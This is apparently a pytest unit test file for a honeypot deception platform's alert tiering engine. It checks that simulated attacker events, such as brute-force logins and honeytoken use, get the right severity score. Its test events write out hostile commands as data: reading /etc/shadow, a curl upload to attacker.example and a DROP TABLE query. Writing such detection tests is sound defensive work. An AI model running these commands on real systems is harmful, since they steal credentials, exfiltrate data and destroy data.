"""Unit tests for the Alert Tiering & Threat Scoring Engine."""

from datetime import datetime, timedelta, timezone
import pytest
from sqlalchemy.orm import Session

from backend.app.models.asset import DeceptiveAsset
from backend.app.models.breadcrumb import BreadcrumbLink
from backend.app.models.event import AttackEvent
from backend.app.models.honeytoken import Honeytoken
from backend.app.models.tenant import Tenant
from backend.app.schemas.incident import AlertTier
from backend.app.services.alert_tiering_service import AlertTieringService
from backend.app.services.incident_service import _compute_risk_score

TENANT_A = "tenant-apex-001"


@pytest.fixture(autouse=True)
def seed_tiering_context(test_db: Session):
    test_db.add_all([
        Tenant(tenant_id=TENANT_A, name="Apex Tenant", is_active=True),
        DeceptiveAsset(
            asset_id="ssh-001", tenant_id=TENANT_A, name="SSH", asset_type="ssh_honeypot", status="active"
        ),
        DeceptiveAsset(
            asset_id="db-001", tenant_id=TENANT_A, name="DB", asset_type="database_honeypot", status="active"
        ),
        Honeytoken(
            token_id="htk-tier-active",
            tenant_id=TENANT_A,
            asset_id="db-001",
            token_type="database_credential",
            name="Active Canary",
            token_value_masked="db:****",
            token_hash="1" * 64,
            status="active",
            token_metadata={},
        ),
        Honeytoken(
            token_id="htk-tier-revoked",
            tenant_id=TENANT_A,
            asset_id="db-001",
            token_type="database_credential",
            name="Revoked Canary",
            token_value_masked="db:****",
            token_hash="2" * 64,
            status="revoked",
            token_metadata={},
        ),
        BreadcrumbLink(
            id="brd-tier-01",
            tenant_id=TENANT_A,
            source_asset_id="ssh-001",
            target_asset_id="db-001",
            honeytoken_id="htk-tier-active",
            placement_path="/home/admin/.env",
            status="active",
            trigger_count=0,
            link_metadata={},
        ),
    ])
    test_db.commit()


def _evt(
    event_id: str,
    event_type: str,
    *,
    asset_id: str = "ssh-001",
    service: str = "ssh",
    source_ip: str = "198.51.100.10",
    status: str = "attempt",
    activity: dict = None,
    metadata: dict = None,
    ts: datetime = None,
) -> AttackEvent:
    return AttackEvent(
        event_id=event_id,
        tenant_id=TENANT_A,
        source_ip=source_ip,
        source_service=service,
        asset_id=asset_id,
        event_type=event_type,
        status=status,
        timestamp=ts or datetime.now(timezone.utc),
        activity=activity or {},
        metadata_=metadata or {},
    )


def test_noise_tier_scoring(test_db: Session):
    svc = AlertTieringService(test_db)

    conn = svc.score_event(_evt("e-conn", "session_connect"))
    assert conn.tier == AlertTier.NOISE and 1 <= conn.score <= 20

    single_fail = svc.score_event(_evt("e-fail-1", "login_failed", status="failed"))
    assert single_fail.tier == AlertTier.NOISE and 1 <= single_fail.score <= 20

    probe_404 = svc.score_event(_evt("e-404", "suspicious_request", service="web", metadata={"status_code": 404}))
    assert probe_404.tier == AlertTier.NOISE and 1 <= probe_404.score <= 20


def test_suspicious_tier_scoring_and_bruteforce_threshold(test_db: Session):
    svc = AlertTieringService(test_db)
    base = datetime.now(timezone.utc)

    # Seed 2 prior failed logins + 1 current = 3 -> SUSPICIOUS
    test_db.add_all([
        _evt("bf-1", "login_failed", status="failed", ts=base - timedelta(seconds=20)),
        _evt("bf-2", "login_failed", status="failed", ts=base - timedelta(seconds=10)),
    ])
    test_db.commit()

    bf3 = svc.score_event(_evt("bf-3", "login_failed", status="failed", ts=base))
    assert bf3.tier == AlertTier.SUSPICIOUS and 21 <= bf3.score <= 50

    db_enum = svc.score_event(_evt("enum", "database_enumeration", asset_id="db-001", service="database"))
    assert db_enum.tier == AlertTier.SUSPICIOUS and 21 <= db_enum.score <= 50

    login_ok = svc.score_event(_evt("ok", "login_success", status="success"))
    assert login_ok.tier == AlertTier.SUSPICIOUS and 21 <= login_ok.score <= 50


def test_high_tier_scoring(test_db: Session):
    svc = AlertTieringService(test_db)

    cmd = svc.score_event(_evt("cmd", "command_execution", status="executed", activity={"command": "uname -a"}))
    assert cmd.tier == AlertTier.HIGH and 51 <= cmd.score <= 80

    dl = svc.score_event(
        _evt("dl", "file_download", service="ftp", asset_id="ftp-001", activity={"filename": "q4_payroll.csv"})
    )
    assert dl.tier == AlertTier.HIGH and 70 <= dl.score <= 80

    sql = svc.score_event(
        _evt("sql", "query_execution", service="database", asset_id="db-001", activity={"query": "SELECT * FROM payroll_2026"})
    )
    assert sql.tier == AlertTier.HIGH and 70 <= sql.score <= 80

    canary_read = svc.score_event(
        _evt("cr", "file_access", asset_id="ssh-001", activity={"path": "/home/admin/.env"})
    )
    assert canary_read.tier == AlertTier.HIGH and canary_read.score == 75


def test_critical_tier_scoring_and_revoked_token_guard(test_db: Session):
    svc = AlertTieringService(test_db)

    lm = svc.score_event(_evt("lm", "login_success", metadata={"lateral_movement_detected": True}))
    assert lm.tier == AlertTier.CRITICAL and lm.score == 95

    htk = svc.score_event(_evt("htk", "login_success", metadata={"honeytoken_id": "htk-tier-active"}))
    assert htk.tier == AlertTier.CRITICAL and htk.score == 90

    privesc = svc.score_event(_evt("pe", "command_execution", activity={"command": "sudo cat /etc/shadow"}))
    assert privesc.tier == AlertTier.CRITICAL and privesc.score == 85

    exfil = svc.score_event(_evt("ex", "command_execution", activity={"command": "curl https://attacker.example/upload"}))
    assert exfil.tier == AlertTier.CRITICAL and exfil.score == 85

    drop_sql = svc.score_event(
        _evt("drop", "query_execution", service="database", asset_id="db-001", activity={"query": "DROP TABLE payroll_2026"})
    )
    assert drop_sql.tier == AlertTier.CRITICAL and drop_sql.score == 85

    # Revoked honeytoken must NOT be scored CRITICAL
    rev = svc.score_event(_evt("rev", "login_success", metadata={"honeytoken_id": "htk-tier-revoked"}))
    assert rev.tier == AlertTier.SUSPICIOUS


def test_risk_score_stays_capped_within_severity_band():
    assert _compute_risk_score("SUSPICIOUS", 48, assets_count=5, mitre_count=10) == 50
    assert _compute_risk_score("HIGH", 78, assets_count=5, mitre_count=10) == 80
    assert _compute_risk_score("CRITICAL", 95, assets_count=5, mitre_count=10) == 100
